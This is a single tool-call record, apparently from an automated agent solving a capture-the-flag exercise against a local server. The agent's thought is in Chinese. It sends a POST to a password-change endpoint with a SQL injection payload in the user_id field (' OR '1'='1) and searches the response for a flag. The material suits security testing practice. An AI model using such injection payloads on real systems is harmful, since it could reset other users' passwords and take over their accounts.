# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用注入payload作为user_id提交密码修改请求，验证写入逻辑是否触发SQL执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比响应差异判断密码修改逻辑是否执行了注入的SQL","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=test\u0026user_id=10032' OR '1'='1\u0026password=newpassword123","redirect-times":0,"regexp-match":"(flag\\{|success|changed|updated|error|SQL|Welcome)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"使用注入payload作为user_id提交密码修改请求，验证写入逻辑是否触发SQL执行","identifier":"sqli_password_change_test","next_movements":[{"id":"try_password_change_sqli","op":"doing"}]}
```

